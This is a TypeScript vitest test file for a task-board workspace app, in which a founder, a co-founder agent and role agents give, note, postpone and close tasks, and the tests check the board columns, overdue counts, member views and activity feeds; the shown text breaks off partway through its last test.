import { expect, test } from "vitest";
import { mcpClient, serveMcp } from "../mcp";
import * as ops from "../ops";
import "./setup";

test("The office's tile tells a missed day from a task left lying, each with the oldest day", async () => {
  const w = await ops.ensureWorkspace({ id: "u-office-late", email: "office-late@b.c" }, "en");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "en" as const };
  const cof = { workspaceId: w.id, actor: "agent:Co-Founder", locale: "en" as const };
  await ops.roleSave(human, { key: "tours", name: "Tours", skillKeys: [] });
  const day = (n: number) => new Date(Date.now() + n * 86400_000).toISOString().slice(0, 10);
  const tile = async (now?: Date) => (await ops.teamOffice(w.id, now)).members.find((m) => m.key === "tours")!;
  expect(await tile()).toMatchObject({ overdue: { count: 0, since: null }, lying: { count: 0, since: null } });

  // A day to follow up with someone outside went by, and one waits on the founder: neither is a missed day.
  await ops.taskGive(cof, { to: "tours", title: "Ask the campsite", waitsOn: "them", due: day(-4) });
  await ops.taskGive(cof, { to: "tours", title: "Release the draft", waitsOn: "founder", due: day(-9) });
  expect(await tile()).toMatchObject({ overdue: { count: 0 }, lying: { count: 1, since: day(-4) } });

  await ops.taskGive(cof, { to: "tours", title: "Check the photos", due: day(-2) });
  await ops.taskGive(cof, { to: "tours", title: "Check the texts", due: day(-6) });
  const plain = await ops.taskGive(cof, { to: "tours", title: "No day given" });
  expect(await tile()).toMatchObject({ overdue: { count: 2, since: day(-6) }, lying: { count: 1 } });
  // The default day counts as lying once it went by.
  expect(plain.dueDefault).toBe(true);
  expect(await tile(new Date(Date.now() + 30 * 86400_000))).toMatchObject({ overdue: { count: 2 }, lying: { count: 2, since: day(-4) } });
});

test("An agent is told how the board shows its tasks, and a report can put a task on the founder", async () => {
  const w = await ops.ensureWorkspace({ id: "u-board-do", email: "board-do@b.c" }, "en");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "en" as const };
  await ops.setMandate(human, "We sell coffee.");
  await ops.roleSave(human, { key: "reach", name: "Reach", skillKeys: [] });
  const reach = { workspaceId: w.id, actor: "agent:Reach", locale: "en" as const, roleKey: "reach" };
  const told = async () => ((await ops.briefing(w.id, "reach")) as { taskBoard?: Record<string, unknown> }).taskBoard;
  expect(await told()).toBeUndefined();
  const task = await ops.taskGive(human, { to: "reach", title: "Ben must decide about the test paths" });
  // The words alone move nothing: the task is counted as up next.
  expect(await told()).toEqual({ do: ops.TASK_BOARD_DO, waitingOnFounder: 0, inProgress: 0, upNext: 1, waitingOnOthers: 0 });

  const report = (more: Partial<ops.WorkReportInput>) => ops.workReport(reach, { agent: "Reach", done: "Looked at the paths.", taskId: task.id, ...more });
  const text = "Say whether /plug stays public.";
  // What does not fit never costs the report: it comes back as a note and the task stays where it was.
  expect((await report({ waitsOn: "Ben" })).notes?.join()).toMatch(/waitsOn is us/);
  expect((await report({ advice: { do: "self", text } })).notes?.join()).toMatch(/waits_on founder/);
  expect((await report({ taskId: undefined, waitsOn: "founder" })).notes?.join()).toMatch(/task_id/);
  expect(await told()).toMatchObject({ upNext: 1 });
  expect((await report({ waitsOn: "founder" })).notes?.join()).toMatch(/without advice/);
  await report({ waitsOn: "founder", advice: { do: "self", text } });
  expect(await told()).toMatchObject({ waitingOnFounder: 1, upNext: 0 });
  expect(await ops.founderTasks(w.id)).toMatchObject([{ id: task.id, advice: { do: "self", text } }]);
  await report({ waitsOn: "them" });
  expect(await told()).toMatchObject({ waitingOnFounder: 0, waitingOnOthers: 1 });
});

test("The board puts every task in one column by whose move it is", async () => {
  const w = await ops.ensureWorkspace({ id: "u-columns", email: "columns@b.c" }, "en");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "en" as const };
  const cof = { workspaceId: w.id, actor: "agent:Co-Founder", locale: "en" as const };
  const day = (n: number) => new Date(Date.now() + n * 86400_000).toISOString().slice(0, 10);
  const next = await ops.taskGive(cof, { title: "Up next" });
  const busy = await ops.taskGive(cof, { title: "Worked on" });
  const out = await ops.taskGive(cof, { title: "Out for a reply", waitsOn: "them", due: day(3) });
  const back = await ops.taskGive(cof, { title: "Follow up now", waitsOn: "them", due: day(-1) });
  const mine = await ops.taskGive(cof, { title: "Sign the lease", waitsOn: "founder" });
  const asked = await ops.taskGive(human, { title: "Choose a name" });
  await ops.taskNote(cof, asked.id, { note: "Looking.", working: true });
  await ops.itemCreate(cof, { direction: "to_human", kind: "request", title: "Which name?", body: "A or B?", taskId: asked.id });
  // One at a time: who starts another task ends the one before.
  await ops.taskNote(cof, busy.id, { note: "Started.", working: true });
  const closed = await ops.taskGive(cof, { title: "Closed" });
  await ops.itemResolve(cof, closed.id, "done", "It is done.");

  const { tasks } = await ops.taskBoard(w.id, { with: "all" });
  const ids = Object.fromEntries(Object.entries(ops.taskColumns(tasks)).map(([c, list]) => [c, list.map((t) => t.id).sort()]));
  expect(ids).toEqual({ you: [mine.id, asked.id].sort(), working: [busy.id], next: [next.id, back.id].sort(), outside: [out.id], done: [closed.id] });
  expect(Object.keys(ids)).toEqual([...ops.TASK_COLUMN]);
  // Work said to be under way counts for some hours only: without a new note the task is up next again.
  const later = await ops.taskBoard(w.id, { with: "all" }, new Date(Date.now() + (ops.TASKS.workingHours + 1) * 3600_000));
  expect(ops.taskColumns(later.tasks).working).toEqual([]);
  // The list without what is closed stays as it was.
  expect((await ops.taskBoard(w.id)).tasks).toHaveLength(tasks.length - 1);
});

test("The co-founder's short check counts the due tasks of members with no AI of their own", async () => {
  const w = await ops.ensureWorkspace({ id: "u-wake-team", email: "wake-team@b.c" }, "en");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "en" as const };
  await ops.roleSave(human, { key: "tours", name: "Tours", skillKeys: [] });
  await ops.roleSave(human, { key: "books", name: "Bookkeeping", skillKeys: [] });
  const co = (await ops.resolveAgentToken(await ops.createAgentToken(human, "Grok")))!;
  const books = (await ops.resolveAgentToken(await ops.roleCreateAccess(human, "books")))!;
  const day = (n: number) => new Date(Date.now() + n * 86400_000).toISOString().slice(0, 10);
  const due = async () => (await ops.wakeCheck(co)).waiting?.teamTasksDue;

  // Not yet due, or a member's whose own AI comes for it: not the co-founder's to come for.
  await ops.taskGive(co, { to: "tours", title: "Later", due: day(5) });
  await ops.taskGive(co, { to: "books", title: "Close the month", due: day(-2) });
  expect(await due()).toBe(0);
  expect((await ops.wakeCheck(books)).waiting).toMatchObject({ tasks: 1, teamTasksDue: 0 });

  const late = await ops.taskGive(co, { to: "tours", title: "Check the tours", due: day(-2) });
  expect(await ops.wakeCheck(co)).toMatchObject({ anything: true, waiting: { tasks: 0, teamTasksDue: 1 } });
  // Waiting on the founder it is theirs to move; back with the team it counts again, until it is closed.
  await ops.taskNote(co, late.id, { note: "Needs the founder's word.", waitsOn: "founder", due: day(-2) });
  expect(await due()).toBe(0);
  await ops.taskNote(co, late.id, { note: "The founder said yes.", waitsOn: "us", due: day(-2) });
  expect(await due()).toBe(1);
  await ops.itemResolve(co, late.id, "done", "All tours checked.");
  expect(await due()).toBe(0);
});

test("Open work in one list: placed, noted step by step, filtered, and carried on from its history", async () => {
  const w = await ops.ensureWorkspace({ id: "u-task-board", name: "Board" }, "en");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "en" as const };
  await ops.roleSave(human, { key: "growth", name: "Growth", skillKeys: [] });
  const cof = { workspaceId: w.id, actor: "agent:Co-Founder", locale: "en" as const };
  const growth = { workspaceId: w.id, actor: "agent:Growth-Bot", locale: "en" as const, roleKey: "growth" };
  const launch = await ops.projectSave(human, { title: "App launch", steps: [{ title: "Listing" }] });
  const mia = await ops.contactSave(human, { name: "Mia Stone", add: [{ kind: "email", value: "mia@example.org" }] });

  // Placed when given: project, contact, link, next step; the co-founder keeps its own open work without a member.
  const thread = await ops.taskGive(cof, { to: "growth", title: "Answer Mia in the forum", project: launch.id, contact: mia.key, link: "https://forum.example.org/t/42", next: "Reply with the install steps", waitsOn: "us" });
  expect(thread).toMatchObject({ project: launch.id, contact: mia.key, link: "https://forum.example.org/t/42", next: "Reply with the install steps", waitingFor: "us" });
  const own = await ops.taskGive(cof, { title: "Fix the store listing" });
  expect(own.to).toBeNull();
  await expect(ops.taskGive(growth, { title: "x" })).rejects.toThrow(/which member/);
  await expect(ops.taskGive(cof, { to: "growth", title: "x", project: "nope" })).rejects.toThrow(/No project/);
  await expect(ops.taskGive(cof, { to: "growth", title: "x", link: "forum/42" })).rejects.toThrow(/https/);
  await expect(ops.taskGive(cof, { to: "growth", title: "x", waitsOn: "maybe" })).rejects.toThrow(/waitsOn/);

  // Noted step by step: only what is given changes, and the history keeps every note.
  await expect(ops.taskNote(growth, thread.id, { note: "" })).rejects.toThrow(/what happened/);
  const noted = await ops.taskNote(growth, thread.id, { note: "Answered in the thread with the install steps.", next: "See whether it worked for her", waitsOn: "them" });
  expect(noted).toMatchObject({ next: "See whether it worked for her", waitingFor: "them", link: "https://forum.example.org/t/42", project: launch.id });
  const [entry] = await ops.journalQuery(w.id, { type: "task.noted", refs: [{ kind: "item", key: thread.id }] });
  expect(entry.details).toMatchObject({ note: "Answered in the thread with the install steps.", before: { waitsOn: "us", next: "Reply with the install steps" } });
  expect((await ops.journalQuery(w.id, { type: "task.noted", refs: [{ kind: "project", key: launch.id }] })).length).toBe(1);

  // One list, by where each stands, by member, project and contact; the human's question makes it wait on them.
  const asked = await ops.taskGive(human, { to: "growth", title: "Check the screenshots" }).catch(() => null);
  expect(asked).toBeTruthy();
  await ops.itemCreate(growth, { direction: "to_human", kind: "request", title: "Should the screenshots show the dark theme too?", taskId: asked!.id });
  let board = await ops.taskBoard(w.id);
  expect(board.counts).toMatchObject({ team: 1, you: 1, outside: 1 });
  expect(board.tasks.find((t) => t.id === thread.id)).toMatchObject({ with: "outside", projectTitle: "App launch", contactName: "Mia Stone" });
  expect((await ops.taskBoard(w.id, { member: "cofounder" })).tasks.map((t) => t.id)).toEqual([own.id]);
  expect((await ops.taskBoard(w.id, { project: launch.id })).tasks.map((t) => t.id)).toEqual([thread.id]);
  expect((await ops.taskBoard(w.id, { contact: mia.key })).tasks.map((t) => t.id)).toEqual([thread.id]);
  expect((await ops.taskBoard(w.id, { with: "outside" })).tasks.map((t) => t.id)).toEqual([thread.id]);

  // She replied: back with the team; once done it shows among the closed for a week.
  await ops.taskNote(growth, thread.id, { note: "She says it works now.", waitsOn: "us", next: "Close it" });
  await ops.itemResolve(growth, thread.id, "done", "Answered, it works for her.");
  await expect(ops.taskNote(growth, thread.id, { note: "too late" })).rejects.toThrow(/closed/);
  board = await ops.taskBoard(w.id, { with: "done" });
  expect(board.tasks.map((t) => t.id)).toContain(thread.id);
  const later = await ops.taskBoard(w.id, { with: "done" }, new Date(Date.now() + (ops.TASKS.closedDays + 1) * 86400_000));
  expect(later.tasks.map((t) => t.id)).not.toContain(thread.id);

  // Whoever comes next reads the history, newest first, with the notes opened.
  const history = await ops.taskHistory(w.id, thread.id);
  expect(history.map((e) => e.type)).toEqual(expect.arrayContaining(["inbox.task.created", "task.noted"]));
  expect(history.find((e) => e.note === "She says it works now.")).toBeTruthy();

  // The same through the tools, and the phone reads the open ones.
  const { client, close } = await mcpClient(cof);
  const tool = async (name: string, args: Record<string, unknown> = {}) => {
    const r = (await client.callTool({ name, arguments: args })) as { isError?: boolean; content: { text: string }[] };
    return { isError: Boolean(r.isError), text: r.content[0].text, json: r.isError ? null : JSON.parse(r.content[0].text) };
  };
  expect((await tool("desk_task_note", { id: own.id, note: "Started on the German text.", next: "English text" })).json).toMatchObject({ next: "English text" });
  expect((await tool("desk_task_list", { member: "cofounder" })).json.tasks).toMatchObject([{ id: own.id, next: "English text", member: "cofounder" }]);
  expect((await tool("desk_task_get", { id: own.id })).json.history[0]).toMatchObject({ type: "task.noted", note: "Started on the German text." });
  await close();
  const phone = await ops.appTasks(w.id);
  expect(phone.tasks.map((t) => [t.title, t.with])).toEqual(expect.arrayContaining([["Fix the store listing", "team"], ["Check the screenshots", "you"]]));

  // Every open task has one day: a week ahead by default, marked so; given, checked; put later while ours, counted.
  const today = new Intl.DateTimeFormat("en-CA", { timeZone: "Europe/Berlin", year: "numeric", month: "2-digit", day: "2-digit" }).format(new Date());
  const plus = (d: number) => new Date(Date.parse(`${today}T12:00:00Z`) + d * 86400_000).toISOString().slice(0, 10);
  expect(await ops.taskGet(w.id, own.id)).toMatchObject({ due: plus(ops.TASKS.defaultDays), dueDefault: true, postponed: 0 });
  await expect(ops.taskGive(cof, { to: "growth", title: "x", due: "next week" })).rejects.toThrow(/YYYY-MM-DD/);
  const listing = await ops.taskGive(cof, { to: "growth", title: "Upload the screenshots", due: plus(2) });
  expect(listing).toMatchObject({ due: plus(2), dueDefault: false });
  expect((await ops.taskNote(growth, listing.id, { note: "Apple wants other sizes; moving it.", due: plus(5) })).postponed).toBe(1);
  expect((await ops.taskNote(growth, listing.id, { note: "Earlier after all.", due: plus(3) })).postponed).toBe(1);
  // Handed to others without a day: the default day comes back, as the day to follow up, and that is no postponing.
  const waiting = await ops.taskNote(growth, listing.id, { note: "Sent to the designer.", waitsOn: "them" });
  expect(waiting).toMatchObject({ waitingFor: "them", due: plus(ops.TASKS.defaultDays), dueDefault: true, postponed: 1 });
  // By the day: the follow-up day come puts it back with the team; the list sorts and filters by when.
  const then = new Date(Date.now() + (ops.TASKS.defaultDays + 1) * 86400_000);
  const due = await ops.taskBoard(w.id, {}, then);
  expect(due.tasks.find((t) => t.id === listing.id)).toMatchObject({ with: "team", when: "overdue", followUp: true });
  expect((await ops.taskBoard(w.id)).tasks.find((t) => t.id === listing.id)).toMatchObject({ with: "outside", when: "week" });
  expect((await ops.taskBoard(w.id, { when: "week" })).tasks.map((t) => t.id)).toContain(listing.id);
  // Given in one go without a day, a member's tasks spread over the days after the default instead of falling due
  // together: at most TASKS.defaultPerDay default days per member and day (the follow-up above already holds one).
  const batch = [];
  for (let i = 0; i <= ops.TASKS.defaultPerDay; i++) batch.push(await ops.taskGive(cof, { to: "growth", title: `Taken over ${i}` }));
  expect(new Set(batch.map((t) => t.due)).size).toBeGreaterThan(1);
  expect(batch.every((t) => t.due! >= plus(ops.TASKS.defaultDays) && t.due! < plus(ops.TASKS.defaultDays + ops.TASKS.defaultSpread))).toBe(true);
  const perDay = Map.groupBy((await ops.taskBoard(w.id)).tasks.filter((t) => t.to === "growth" && t.dueDefault && t.with !== "done"), (t) => t.due);
  expect(Math.max(...[...perDay.values()].map((l) => l.length))).toBeLessThanOrEqual(ops.TASKS.defaultPerDay);
  expect(batch.every((t) => t.dueDefault)).toBe(true);
  for (const t of batch) await ops.taskCancel(cof, t.id, "Only to test the spread.");
  // Too many overdue for one member: told to tidy up first, nothing refused; the desk's line counts them.
  for (let i = 0; i < 5; i++) await ops.taskGive(cof, { to: "growth", title: `Old thing ${i}`, due: plus(-3) });
  let tidy = await ops.taskBoard(w.id);
  expect(tidy).toMatchObject({ overdueMax: 5, overdue: { growth: 5 }, tidy: [] });
  expect(await ops.taskOverdueCount(w.id)).toBe((await ops.taskBoard(w.id, { when: "overdue" })).tasks.length);
  expect(await ops.taskOverdueCount(w.id, then)).toBe((await ops.taskBoard(w.id, { when: "overdue" }, then)).tasks.length);
  // The founder's headline counts only what is overdue and waits on them; the team's overdue tasks are the team's.
  expect(await ops.founderOverdueCount(w.id)).toBe((await ops.taskBoard(w.id, { when: "overdue" })).tasks.filter((t) => t.with === "you").length);
  const onFounder = await ops.taskGive(cof, { to: "growth", title: "Needs the founder's sign-in", due: plus(-2) });
  const beforeFounder = await ops.founderOverdueCount(w.id);
  await ops.taskNote(growth, onFounder.id, { note: "Only the founder can sign in there.", waitsOn: "founder", due: plus(-2) });
  expect(await ops.founderOverdueCount(w.id)).toBe(beforeFounder + 1);
  await ops.taskCancel(cof, onFounder.id, "Only to test the count.");
  await ops.taskGive(cof, { to: "growth", title: "One more old thing", due: plus(-1) });
  tidy = await ops.taskBoard(w.id);
  expect(tidy.tidy).toEqual(["growth"]);
  expect(tidy.tasks[0].when).toBe("overdue");
  const told = await ops.briefing(w.id, "growth");
  expect(told).toMatchObject({ tidyFirst: ops.TIDY_FIRST, overdueTasks: { count: 6, max: 5 } });
  expect((await ops.briefing(w.id, "nobody-else")).tidyFirst).toBeUndefined();
  await ops.ruleSave(human, { key: "tasks_overdue_max", kind: "value", title: "Overdue at most", value: 10, unit: "" });
  expect((await ops.taskBoard(w.id)).tidy).toEqual([]);
  expect((await ops.appTasks(w.id)).tasks.find((t) => t.title === "One more old thing")).toMatchObject({ when: "overdue", due: plus(-1) });

  // In groups by what the tasks hang on, never guessed: overdue groups first, then by their next day, those without last.
  const fixes = await ops.projectSave(cof, { title: "Store fixes", steps: [] });
  for (let i = 0; i < 2; i++) await ops.taskNote(growth, (await ops.taskBoard(w.id)).tasks.find((t) => t.title === `Old thing ${i}`)!.id, { note: "Belongs to the store fixes.", project: fixes.id });
  const open = (await ops.taskBoard(w.id)).tasks;
  const byProject = ops.taskGroups(open, "project");
  expect(byProject[0]).toMatchObject({ key: fixes.id, label: "Store fixes", open: 2, overdue: 2, next: plus(-3) });
  expect(byProject.at(-1)).toMatchObject({ key: null });
  expect(byProject.reduce((n, g) => n + g.tasks.length, 0)).toBe(open.length);
  expect(ops.taskGroups(open, "when").map((g) => g.key)).toEqual(["overdue", "week"]);
  expect(ops.taskGroups(open, "member").find((g) => g.key === "cofounder")?.tasks.map((t) => t.id)).toEqual([own.id]);
  expect(ops.taskGroups(open, "contact").every((g) => g.key === null)).toBe(true);
  expect((await ops.appTasks(w.id)).tasks.find((t) => t.title === "Old thing 0")).toMatchObject({ project: "Store fixes", projectId: fixes.id, memberKey: "growth" });
  // Many open tasks outside any project: the member is told to put those that belong together into one; nothing refused.
  expect((await ops.briefing(w.id, "growth")).looseTasks).toBeUndefined();
  for (let i = 0; i < ops.TASKS.loose; i++) await ops.taskGive(cof, { to: "growth", title: `Forum answer ${i}` });
  expect((await ops.briefing(w.id, "growth")).looseTasks).toMatchObject({ max: ops.TASKS.loose, do: ops.LOOSE_TASKS });

  // A merged contact takes the open tasks about it along; a removed one leaves them about nobody.
  const mia2 = await ops.contactSave(human, { name: "Mia S." });
  const other = await ops.taskGive(cof, { to: "growth", title: "Send Mia the beta link", contact: mia2.key });
  await ops.contactMerge(human, mia.key, mia2.key);
  expect((await ops.taskGet(w.id, other.id)).contact).toBe(mia.key);
  await ops.contactRemove(human, mia.key);
  expect((await ops.taskGet(w.id, other.id)).contact).toBeUndefined();
});
test("The team's office and one member's page: what it does, needs, has and has open, read off what names it", async () => {
  const w = await ops.ensureWorkspace({ id: "u-member-view", name: "Office" }, "en");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "en" as const };
  const care = await ops.skillSave(human, { name: "Answer customer mail", summary: "Daily.", body: "1. Read the inbox.", kpis: ["reply_hours"] });
  await ops.kpiUpsert(human, { key: "reply_hours", name: "Hours to a reply", unit: "h", direction: "down" });
  await ops.kpiRecord(human, "reply_hours", 6);
  await ops.kpiRecord(human, "reply_hours", 3);
  await ops.kpiUpsert(human, { key: "views", name: "Film views", direction: "up" });
  // The journey: one stage measured by the care bot's figure, one by nobody's.
  await ops.journeyStageSave(human, { name: "Asks a question", kpi: "reply_hours" });
  await ops.journeyStageSave(human, { name: "Watches a film", kpi: "views" });
  const film = await ops.skillSave(human, { name: "Cut short films", summary: "On request.", body: "1. Cut." });
  await ops.roleSave(human, { key: "care", name: "Customer care", skillKeys: [care.key] });
  await ops.roleSave(human, { key: "video", name: "Video bot", skillKeys: [film.key] });
  const cof = { workspaceId: w.id, actor: "agent:Co-Founder", locale: "en" as const };
  const careBot = { workspaceId: w.id, actor: "agent:Care-Bot", locale: "en" as const, roleKey: "care" };

  // A question a member puts to the human names that member.
  const ask = await ops.itemCreate(careBot, { direction: "to_human", kind: "approval", title: "Refund 184 € for #10432?" });
  expect(ask.fromRole).toBe("care");
  // Knowledge and rules belong to a member through its skills; what holds for all work is only counted.
  const tone = await ops.docWrite(human, { title: "Tone of customer mail", body: "Short and kind.", kind: "guideline", skills: [care.key] });
  await ops.docWrite(human, { title: "Cutting style", body: "Fast cuts.", kind: "guideline", skills: [film.key] });
  await ops.docWrite(human, { title: "What we sell", body: "Shoes.", kind: "facts" });
  await ops.ruleSave(human, { kind: "value", title: "Refund without asking up to", value: 50, unit: "€", skills: [care.key] });
  await ops.accountSave(human, { name: "Support mailbox", service: "mail", handle: "support@example.org", roleKeys: ["care"] });
  // Its tasks, one in a project with a file and a document on it, one waiting outside, and one it gave the video bot.
  const launch = await ops.projectSave(human, { title: "Winter season", steps: [{ title: "Templates" }, { title: "Launch" }] });
  const sizes = await ops.taskGive(cof, { to: "care", title: "Template for size questions", project: launch.id });
  const late = await ops.taskGive(cof, { to: "care", title: "Late delivery to 8xxxx", waitsOn: "them" });
  await ops.taskNote(careBot, sizes.id, { note: "Drafted the first half.", next: "Add the film" });
  const asked = await ops.taskGive(careBot, { to: "video", title: "Film: how to measure your size" });
  const pdf = await ops.fileStore(human, { name: "sizes.txt", mime: "text/plain", bytes: new TextEncoder().encode("S M L"), origin: "upload", refs: [{ kind: "item", key: sizes.id }] });
  const draft = await ops.documentCreate(human, { title: "Size answers", text: "Draft", about: [{ kind: "role", key: "care" }] });
  // Its day in the timetable.
  const plan = await ops.scheduleSave(human, { title: "Read the inbox", roleKey: "care", recurrence: { freq: "daily", time: "09:00" } });

  const office = await ops.teamOffice(w.id);
  const careTile = office.members.find((m) => m.key === "care")!;
  expect(careTile).toMatchObject({ needsYou: 1, firstNeed: "Refund 184 € for #10432?", openTasks: 2, waitsOn: { kind: "member", member: "video", title: asked.title } });
  expect(careTile.doing).toMatchObject({ kind: "task", title: sizes.title, next: "Add the film" });
  expect(office.members.find((m) => m.key === "video")).toMatchObject({ needsYou: 0, openTasks: 1, doing: null, waitsOn: null });

  const view = await ops.memberView(w.id, "care");
  expect(view.role).toMatchObject({ key: "care", name: "Customer care" });
  expect(view.needsYou.map((i) => i.id)).toEqual([ask.id]);
  expect(view.tasks.map((t) => t.id).sort()).toEqual([sizes.id, late.id].sort());
  expect(view.gave.map((t) => t.id)).toEqual([asked.id]);
  expect(view.skills.map((k) => k.key)).toEqual([care.key]);
  expect(view.knowledge.map((d) => d.id)).toEqual([tone.id]);
  expect(view.knowledgeForAll).toBeGreaterThanOrEqual(1);
  expect(view.rules.map((r) => r.title)).toEqual(["Refund without asking up to"]);
  expect(view.accounts.map((a) => a.name)).toEqual(["Support mailbox"]);
  expect(view.projects).toEqual([expect.objectContaining({ id: launch.id, title: "Winter season", steps: 2, done: 0, next: "Templates" })]);
  expect(view.files.map((f) => f.id)).toEqual([pdf.id]);
  expect(view.documents.map((d) => d.id)).toEqual([draft.id]);
  expect(view.day.every((o) => o.roleKey === "care")).toBe(true);
  expect([...view.day, ...view.upcoming].some((o) => o.scheduleId === plan.id)).toBe(true);
  // The video bot sees none of it.
  const video = await ops.memberView(w.id, "video");
  expect(video).toMatchObject({ needsYou: [], gave: [], knowledge: [expect.objectContaining({ title: "Cutting style" })], rules: [], accounts: [], files: [], documents: [] });
  expect(video.tasks.map((t) => t.id)).toEqual([asked.id]);
  await expect(ops.memberView(w.id, "nobody")).rejects.toThrow(/no team member/);

  // Its figures are those its skills should move, with where they stand; its stages those they measure.
  expect(view.figures).toEqual([expect.objectContaining({ key: "reply_hours", name: "Hours to a reply", value: 3, before: 6, unit: "h" })]);
  expect(view.stages).toEqual([expect.objectContaining({ key: "asks_a_question", name: "Asks a question", figures: ["Hours to a reply"], project: false })]);
  expect(video).toMatchObject({ figures: [], stages: [] });

  // What it does now is what it says: a task it works on, one at a time, for a few hours after its last note.
  await ops.taskNote(careBot, sizes.id, { note: "Writing the second half now.", working: true });
  expect((await ops.teamOffice(w.id)).members.find((m) => m.key === "care")!.doing).toMatchObject({ kind: "working", title: sizes.title });
  expect((await ops.memberView(w.id, "care")).working).toMatchObject({ id: sizes.id });
  await ops.taskNote(careBot, late.id, { note: "Calling the courier.", working: true });
  const after = await ops.memberView(w.id, "care");
  expect(after.working).toMatchObject({ id: late.id });
  expect(after.tasks.filter((t) => t.working).map((t) => t.id)).toEqual([late.id]);
  const later = new Date(Date.now() + (ops.TASKS.workingHours + 1) * 3600_000);
  expect((await ops.memberView(w.id, "care", later)).working).toBeNull();
  await ops.taskNote(careBot, late.id, { note: "Stopped, the courier calls back.", working: false });
  expect((await ops.memberView(w.id, "care")).working).toBeNull();
  const noted = await ops.journalQuery(w.id, { type: "task.noted", refs: [{ kind: "item", key: late.id }] });
  expect(noted.map((e) => (e.details as { working?: boolean }).working)).toEqual(expect.arrayContaining([true, false]));

  // In front of the members, the founder's own desk and the co-founder: what names no member is the co-founder's.
  const coAsk = await ops.itemCreate(cof, { direction: "to_human", kind: "request", title: "Which carrier for the winter?" });
  await ops.itemCreate(human, { direction: "to_agent", kind: "task", title: "Check the winter prices" });
  const own = await ops.taskGive(cof, { title: "Compare two carriers" });
  await ops.taskNote(cof, own.id, { note: "Asked both for prices.", working: true });
  const front = await ops.teamOffice(w.id);
  expect(front.you).toMatchObject({ needsYou: 2, carry: 0, gave: 1 });
  expect(front.cofounder).toMatchObject({ key: "cofounder", needsYou: 1, firstNeed: coAsk.title, openTasks: 2, doing: { kind: "working", title: "Compare two carriers" }, waitsOn: { kind: "member" } });
  expect(front.members.find((m) => m.key === "care")!.needsYou).toBe(1);
  const coPage = await ops.memberView(w.id, "cofounder");
  expect(coPage.needsYou.map((i) => i.id)).toEqual([coAsk.id]);
  expect(coPage.tasks.map((t) => t.title).sort()).toEqual(["Check the winter prices", "Compare two carriers"]);
  expect(coPage.working).toMatchObject({ id: own.id });
  expect(coPage.gave.map((t) => t.to).sort()).toEqual(["care", "care"]);
  expect(coPage.skills).toEqual([]);

  // A desk's conversation: what a member said and did, to whom and why, and what was said to it; every entry its
  // access writes carries it as `by`.
  const feed = await ops.memberFeed(w.id, "care");
  expect(feed.find((r) => r.type === "task.noted" && r.text.includes("Drafted the first half"))).toMatchObject({ kind: "work", by: "care", task: sizes.id });
  expect(feed.find((r) => r.type === "inbox.task.created" && r.task === asked.id)).toMatchObject({ kind: "team", by: "care", with: [expect.objectContaining({ member: "video" })] });
  expect(feed.find((r) => r.type === "inbox.task.created" && r.task === sizes.id)).toMatchObject({ kind: "team", by: "cofounder" });
  expect(feed.find((r) => r.type === "inbox.approval.created")).toMatchObject({ kind: "you", by: "care", ask: ask.id });
  expect(feed.every((r, i) => i === 0 || feed[i - 1].at >= r.at)).toBe(true);
  // Why is never what the line already says: a note on a task names the task in its text.
  expect(feed.filter((r) => r.why).every((r) => !r.text.includes(r.why!.label))).toBe(true);
  const [stamped] = await ops.journalQuery(w.id, { type: "inbox.approval.created", refs: [{ kind: "by", key: "care" }], limit: 1 });
  expect(stamped).toBeDefined();
  // The founder's answer reaches the member's desk, on the right.
  await ops.itemResolve(human, ask.id, "done", "Yes, refund it.");
  expect((await ops.memberFeed(w.id, "care")).find((r) => r.type === "inbox.approval.done")).toMatchObject({ kind: "you", mine: true, by: "founder" });
  // The video bot hears of the task it was given, and of nothing the care bot said to the founder.
  const videoFeed = await ops.memberFeed(w.id, "video");
  expect(videoFeed.some((r) => r.task === asked.id)).toBe(true);
  expect(videoFeed.some((r) => r.type.startsWith("inbox.approval"))).toBe(false);
  // The co-founder's desk holds what its own agents did and what the founder said that names no member.
  const coFeed = await ops.memberFeed(w.id, "cofounder");
  expect(coFeed.some((r) => r.type === "task.noted" && r.text.includes("Asked both for prices"))).toBe(true);
  expect(coFeed.some((r) => r.mine && r.text.includes("Check the winter prices"))).toBe(true);
  expect(coFeed.some((r) => r.by === "care")).toBe(false);
  await expect(ops.memberFeed(w.id, "nobody")).rejects.toThrow(/no team member/);

  // The knowledge page's link from a member: only what its skills look up.
  expect((await ops.docList(w.id, undefined, { skills: [care.key] })).map((d) => d.id)).toEqual([tone.id]);
  expect(await ops.docList(w.id, undefined, { skills: [] })).toEqual([]);
  expect(await ops.journalVerify(w.id)).toMatchObject({ intact: true });
});
test("Tasks between team members: a number, a state, and the human sees who waits on whom", async () => {
  const w = await ops.ensureWorkspace({ id: "u-team-tasks", name: "Team" }, "de");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "de" as const };
  await ops.roleSave(human, { key: "growth", name: "Growth", skillKeys: [] });
  await ops.roleSave(human, { key: "product", name: "Product", skillKeys: [] });
  const growth = { workspaceId: w.id, actor: "agent:Growth-Bot", locale: "de" as const, roleKey: "growth" };
  const product = { workspaceId: w.id, actor: "agent:Product-Bot", locale: "de" as const, roleKey: "product" };
  const whole = { workspaceId: w.id, actor: "agent:Co-Founder", locale: "de" as const };

  // Only to a member that exists, never to oneself, and an access with a role cannot ask as another.
  await expect(ops.taskGive(growth, { to: "nobody", title: "x" })).rejects.toThrow(/no team member/);
  await expect(ops.taskGive(growth, { to: "growth", title: "x" })).rejects.toThrow(/another member/);
  await expect(ops.taskGive(growth, { to: "product", from: "product", title: "x" })).rejects.toThrow(/works as "growth"/);

  const task = await ops.taskGive(growth, { to: "product", title: "Startseite: Satz austauschen", body: "Wofür: Positionierung. Fertig, wenn der neue Satz live ist." });
  expect(task).toMatchObject({ from: "growth", to: "product", state: "working", team: true });
  expect((await ops.journalQuery(w.id, { type: "inbox.task.created", refs: [{ kind: "role", key: "product" }] })).length).toBe(1);

  // The member it is for finds it in its briefing, the giver sees it as given; the human's own tasks stay apart.
  await ops.itemCreate(human, { direction: "to_agent", kind: "task", title: "Vom Menschen" });
  const forProduct = (await ops.briefing(w.id, "product")) as { tasksFromYourTeam?: { id: string; from: string }[]; tasksYouGave?: unknown[]; openTasksFromHuman: { title: string }[] };
  expect(forProduct.tasksFromYourTeam).toMatchObject([{ id: task.id, from: "growth" }]);
  expect(forProduct.tasksYouGave).toBeUndefined();
